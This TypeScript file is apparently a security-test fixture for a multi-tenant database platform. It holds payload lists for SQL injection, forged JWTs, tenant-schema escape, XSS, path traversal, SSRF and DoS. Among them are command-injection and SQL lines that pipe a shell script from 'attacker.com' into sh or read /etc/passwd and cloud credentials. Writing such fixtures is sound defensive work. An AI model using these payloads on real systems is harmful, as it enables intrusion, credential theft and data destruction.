/**
 * Security Test Payloads
 * =====================
 * Attack payloads for security testing based on SECURITY_AUDIT.md
 *
 * SOC 2 Coverage:
 * - CC6.6: Logical access security testing
 * - CC6.7: System threat monitoring
 * - CC7.1: Security incident detection
 */

// =============================================================================
// SQL INJECTION PAYLOADS
// Based on Attack #1 & #2 from SECURITY_AUDIT.md
// =============================================================================

export const SQL_INJECTION_PAYLOADS = {
  // orderBy parameter attacks (Attack #1)
  orderBy: [
    // Basic injection attempts
    'id"; DROP TABLE users--',
    'id\'; DROP TABLE users--',
    'id; SELECT pg_sleep(5)--',
    'id" UNION SELECT * FROM _vaultbrix.tenants--',
    'id"; SELECT password FROM auth.users--',

    // Time-based blind SQL injection
    'id"; SELECT pg_sleep(5)--',
    'id" AND (SELECT pg_sleep(5))--',
    'id" OR 1=1; SELECT pg_sleep(5)--',

    // UNION-based injection
    'id" UNION SELECT 1,2,3,4,5--',
    'id" UNION ALL SELECT table_name,NULL,NULL FROM information_schema.tables--',
    'id") UNION SELECT username,password FROM users--',

    // Comment-based injection
    'id--',
    'id/**/--',
    'id#',
    'id;--',

    // Escape attempts
    '(SELECT password FROM auth.users LIMIT 1)',
    '1; DROP SCHEMA tenant_abc CASCADE',
    '1 OR 1=1',
    '1\' OR \'1\'=\'1',

    // Stacked queries
    'id; INSERT INTO users VALUES(\'hacker\')--',
    'id; UPDATE users SET role=\'admin\'--',

    // Advanced payloads
    'id"; COPY (SELECT *) TO PROGRAM \'curl attacker.com\'--',
    'id"; SELECT lo_import(\'/etc/passwd\')--',
  ],

  // Raw query endpoint attacks (Attack #2)
  rawQuery: [
    // Schema escape attempts
    'SET search_path TO public; SELECT * FROM _vaultbrix.tenants',
    'SET search_path TO _vaultbrix; SELECT * FROM tenants',
    'SET ROLE postgres; SELECT * FROM pg_shadow',

    // Privilege escalation
    'CREATE USER hacker WITH SUPERUSER PASSWORD \'hacked\'',
    'ALTER ROLE authenticated WITH SUPERUSER',
    'GRANT ALL PRIVILEGES ON ALL TABLES TO public',

    // Data exfiltration
    'COPY (SELECT * FROM auth.users) TO \'/tmp/dump.csv\'',
    'SELECT * FROM vault.decrypted_secrets',
    'SELECT * FROM auth.users',

    // Backdoor creation
    'CREATE OR REPLACE FUNCTION backdoor() RETURNS TEXT AS $$ SELECT current_setting(\'request.jwt.claims\') $$ LANGUAGE SQL SECURITY DEFINER',

    // Destructive attacks
    'DROP SCHEMA tenant_victim CASCADE',
    'TRUNCATE _vaultbrix.tenants CASCADE',
    'DELETE FROM auth.users WHERE 1=1',

    // File system access
    'SELECT pg_read_file(\'/etc/passwd\')',
    'SELECT lo_export(12345, \'/tmp/shell.sh\')',
    'COPY shell FROM PROGRAM \'id\'',

    // Blocked patterns from sqlValidator
    'DROP TABLE users',
    'TRUNCATE users',
    'CREATE EXTENSION dblink',
    'ALTER SYSTEM SET ...',
    'GRANT ALL ON ALL',
    'REVOKE ALL FROM authenticated',
  ],
};

// =============================================================================
// JWT/AUTH ATTACK PAYLOADS
// Based on Attack #3, #12 from SECURITY_AUDIT.md
// =============================================================================

/**
 * Generate a fake JWT token for testing (base64 encoded parts)
 * These are intentionally malformed for security testing
 */
function generateTestJWT(
  header: Record<string, unknown>,
  payload: Record<string, unknown>,
  signature = 'fakesig'
): string {
  const b64Header = Buffer.from(JSON.stringify(header)).toString('base64url');
  const b64Payload = Buffer.from(JSON.stringify(payload)).toString('base64url');
  return `${b64Header}.${b64Payload}.${signature}`;
}

/**
 * JWT attack payloads - generated at runtime to avoid secret scanning
 */
export const JWT_ATTACK_PAYLOADS = {
  // Algorithm confusion attacks (Attack #12)
  algorithmConfusion: {
    // 'none' algorithm attack - generates token at runtime
    get noneAlgorithm() {
      return generateTestJWT({ alg: 'none', typ: 'JWT' }, { sub: 'admin', role: 'admin' }, '');
    },

    // Empty algorithm
    get emptyAlgorithm() {
      return generateTestJWT({ alg: '', typ: 'JWT' }, { sub: 'admin', role: 'admin' }, 'invalid');
    },

    // RS256 to HS256 downgrade (if server uses asymmetric)
    get rs256Downgrade() {
      return generateTestJWT({ alg: 'RS256', typ: 'JWT' }, { sub: 'admin', role: 'admin' }, 'fakeRS256sig');
    },
  },

  // Token manipulation
  tokenManipulation: {
    // Invalid signature
    get invalidSignature() {
      return generateTestJWT({ alg: 'HS256', typ: 'JWT' }, { sub: 'test' }, 'INVALID_SIGNATURE');
    },

    // Tampered payload (base64 modified)
    get tamperedPayload() {
      return generateTestJWT({ alg: 'HS256', typ: 'JWT' }, { sub: 'admin', role: 'superadmin' }, 'originalsig');
    },

    // Truncated token
    get truncatedToken() {
      const header = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
      return `${header}.`;
    },

    // Missing parts
    get missingSignature() {
      const header = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
      const payload = Buffer.from(JSON.stringify({ sub: 'test' })).toString('base64url');
      return `${header}.${payload}`;
    },
  },

  // Role escalation payloads (injected into token claims)
  roleEscalation: [
    { role: 'admin' },
    { role: 'superadmin' },
    { role: 'service' },
    { is_super_admin: true },
    { role: 'admin', is_super_admin: true },
  ],
};

// =============================================================================
// TENANT ISOLATION ATTACK PAYLOADS
// Based on Attack #6 from SECURITY_AUDIT.md
// =============================================================================

export const TENANT_ISOLATION_PAYLOADS = {
  // Schema escape via X-Tenant-ID header
  schemaEscape: [
    // Injection attempts
    'abc\'; SET search_path TO _vaultbrix--',
    'abc"; DROP SCHEMA tenant_victim CASCADE--',
    'abc\'; SELECT * FROM _vaultbrix.tenants--',

    // Path traversal style
    '../_vaultbrix',
    '../../public',
    'tenant_abc/../_vaultbrix',

    // SQL wildcards
    '%',
    '*',
    'tenant_%',

    // Special characters
    'abc;',
    'abc--',
    'abc/*',
    'abc\'',
    'abc"',

    // Unicode bypass attempts
    'abc\u0000',
    'abc\n',
    'abc\r\n',
  ],

  // Cross-tenant access attempts
  crossTenant: [
    // Accessing another tenant's schema
    { attackerTenant: 'tenant_a', targetSchema: 'tenant_b' },
    // Accessing system schema
    { attackerTenant: 'tenant_a', targetSchema: '_vaultbrix' },
    // Accessing auth schema
    { attackerTenant: 'tenant_a', targetSchema: 'auth' },
    // Accessing public schema
    { attackerTenant: 'tenant_a', targetSchema: 'public' },
  ],
};

// =============================================================================
// INPUT VALIDATION ATTACK PAYLOADS
// =============================================================================

export const INPUT_VALIDATION_PAYLOADS = {
  // XSS payloads (for stored XSS via API)
  xss: [
    '<script>alert("XSS")</script>',
    '<img src=x onerror=alert("XSS")>',
    '<svg onload=alert("XSS")>',
    '"><script>alert("XSS")</script>',
    '\';alert(String.fromCharCode(88,83,83))//\';alert(String.fromCharCode(88,83,83))//";',
    '<iframe src="javascript:alert(\'XSS\')">',
    '{{constructor.constructor(\'alert(1)\')()}}',
    '${alert(1)}',
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
  ],

  // Path traversal
  pathTraversal: [
    '../../../etc/passwd',
    '..\\..\\..\\etc\\passwd',
    '....//....//....//etc/passwd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
    '..%252f..%252f..%252fetc/passwd',
    '/etc/passwd',
    'file:///etc/passwd',
  ],

  // Command injection
  commandInjection: [
    '; ls -la',
    '| cat /etc/passwd',
    '`id`',
    '$(whoami)',
    '& ping -c 10 attacker.com',
    '\n/bin/sh',
    '|| curl attacker.com/shell.sh | sh',
  ],

  // Buffer overflow / DoS
  bufferOverflow: [
    'A'.repeat(10000),
    'A'.repeat(100000),
    '\x00'.repeat(1000),
    String.fromCharCode(0).repeat(1000),
  ],

  // JSON injection
  jsonInjection: [
    '{"__proto__":{"admin":true}}',
    '{"constructor":{"prototype":{"admin":true}}}',
    '{"$ne":null}',
    '{"$gt":""}',
  ],

  // Table/column name injection
  identifierInjection: [
    'users; DROP TABLE--',
    'users"; SELECT *--',
    'users\'; DELETE FROM--',
    'users`; DROP TABLE`--',
    '__proto__',
    'constructor',
    'prototype',
  ],
};

// =============================================================================
// RATE LIMITING BYPASS PAYLOADS
// Based on Attack #7, #13 from SECURITY_AUDIT.md
// =============================================================================

export const RATE_LIMIT_BYPASS_PAYLOADS = {
  // Header manipulation
  headerManipulation: [
    { 'X-Forwarded-For': '1.1.1.1' },
    { 'X-Real-IP': '2.2.2.2' },
    { 'CF-Connecting-IP': '3.3.3.3' },
    { 'X-Originating-IP': '4.4.4.4' },
    { 'True-Client-IP': '5.5.5.5' },
    { 'X-Client-IP': '6.6.6.6' },
    { 'X-Forwarded-For': '127.0.0.1' },
    { 'X-Forwarded-For': 'localhost' },
  ],

  // Multiple headers
  multipleHeaders: {
    'X-Forwarded-For': '1.1.1.1, 2.2.2.2, 3.3.3.3',
    'X-Real-IP': '4.4.4.4',
    'CF-Connecting-IP': '5.5.5.5',
  },
};

// =============================================================================
// CORS BYPASS PAYLOADS
// Based on Attack #15 from SECURITY_AUDIT.md
// =============================================================================

export const CORS_BYPASS_PAYLOADS = {
  // Origin manipulation
  maliciousOrigins: [
    'https://evil.com',
    'https://vaultbrix.evil.com',
    'https://evil-vaultbrix.com',
    'https://vaultbrix.com.evil.com',
    'http://localhost:3000', // Should be blocked in production
    'null',
    '',
    'https://app.vaultbrix.com.evil.com',
  ],

  // Valid origins (should be allowed)
  validOrigins: [
    'https://app.vaultbrix.com',
    'https://dashboard.vaultbrix.com',
  ],
};

// =============================================================================
// SSRF PAYLOADS
// Based on Attack #19 from SECURITY_AUDIT.md
// =============================================================================

export const SSRF_PAYLOADS = {
  // Internal network access
  internalUrls: [
    'http://169.254.169.254/latest/meta-data/',
    'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    'http://localhost:5432',
    'http://127.0.0.1:6379',
    'http://10.0.0.1',
    'http://192.168.1.1',
    'http://172.16.0.1',
    'http://[::1]:8080',
    'http://0.0.0.0',
    'http://0177.0.0.1', // Octal
    'http://2130706433', // Decimal
    'http://0x7f.0x0.0x0.0x1', // Hex
  ],

  // DNS rebinding
  dnsRebinding: [
    'http://localtest.me',
    'http://spoofed.burpcollaborator.net',
  ],

  // Protocol smuggling
  protocolSmuggling: [
    'file:///etc/passwd',
    'dict://localhost:11211/',
    'gopher://localhost:6379/_*1%0d%0a$4%0d%0ainfo%0d%0a',
    'ldap://localhost:389',
  ],
};

// =============================================================================
// STORAGE SECURITY PAYLOADS
// Based on Attack #8 from SECURITY_AUDIT.md
// =============================================================================

export const STORAGE_PAYLOADS = {
  // Bucket enumeration
  bucketEnumeration: [
    'private',
    'public',
    'avatars',
    'uploads',
    'backups',
    'secrets',
    'credentials',
  ],

  // Path traversal in storage
  storagePathTraversal: [
    '../../../etc/passwd',
    '..%2f..%2f..%2fetc/passwd',
    '....//....//etc/passwd',
    '/etc/passwd',
    'public/../private/secret.txt',
  ],

  // Filename injection
  filenameInjection: [
    '../shell.php',
    'test.php%00.jpg',
    'test.jpg.php',
    '<script>.jpg',
    'file;name.jpg',
    'file|name.jpg',
    'file`id`.jpg',
  ],
};

// =============================================================================
// DOS ATTACK PAYLOADS
// Based on Attack #9 from SECURITY_AUDIT.md
// =============================================================================

export const DOS_PAYLOADS = {
  // Expensive SQL queries
  expensiveQueries: [
    // Cartesian product
    'SELECT * FROM large_table a, large_table b, large_table c',

    // Recursive CTE without limit
    'WITH RECURSIVE bomb AS (SELECT 1 UNION ALL SELECT n+1 FROM bomb) SELECT * FROM bomb',

    // Full table scan
    'SELECT * FROM huge_table WHERE unindexed_column LIKE \'%needle%\'',

    // Regex DoS (ReDoS)
    'SELECT * FROM users WHERE email ~ \'^(a+)+$\'',

    // Many JOINs
    'SELECT * FROM t1 JOIN t2 ON 1=1 JOIN t3 ON 1=1 JOIN t4 ON 1=1 JOIN t5 ON 1=1 JOIN t6 ON 1=1',

    // Generate series
    'SELECT * FROM generate_series(1, 1000000000)',

    // Sleep
    'SELECT pg_sleep(60)',
  ],

  // Large payloads
  largePayloads: {
    size1MB: 'A'.repeat(1024 * 1024),
    size10MB: 'A'.repeat(10 * 1024 * 1024),
  },
};

// =============================================================================
// HELPER FUNCTIONS
// =============================================================================

/**
 * Generate a random IP for testing rate limit bypass
 */
export function generateRandomIP(): string {
  return `${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}`;
}

/**
 * Generate attack report entry
 */
export interface AttackTestResult {
  attack: string;
  category: string;
  payload: string;
  expectedBehavior: 'blocked' | 'sanitized' | 'error';
  actualStatus: number;
  passed: boolean;
  details?: string;
}

/**
 * SOC 2 security test categories mapping
 */
export const SOC2_MAPPING = {
  'SQL Injection': ['CC6.6', 'CC6.7'],
  'JWT Security': ['CC6.1', 'CC6.2'],
  'Tenant Isolation': ['CC6.1', 'CC6.3'],
  'Input Validation': ['CC6.6', 'CC6.7'],
  'Rate Limiting': ['CC6.6', 'CC7.1'],
  'CORS': ['CC6.6'],
  'SSRF': ['CC6.6', 'CC6.7'],
  'Storage Security': ['CC6.1', 'CC6.6'],
  'DoS Protection': ['CC6.6', 'A1.1'],
};
